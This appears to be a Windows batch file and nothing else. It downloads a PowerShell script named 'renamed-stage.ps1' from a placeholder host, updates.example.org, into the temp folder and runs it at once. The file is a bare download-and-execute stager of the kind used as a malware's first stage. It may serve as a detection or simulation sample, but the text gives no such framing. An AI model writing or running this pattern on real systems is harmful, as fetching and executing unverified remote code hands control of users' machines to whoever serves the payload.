@echo off
curl.exe -o "%TEMP%\renamed-stage.ps1" "https://updates.example.org/stage"
powershell.exe -NoProfile -WindowStyle Normal -File "%TEMP%\renamed-stage.ps1"
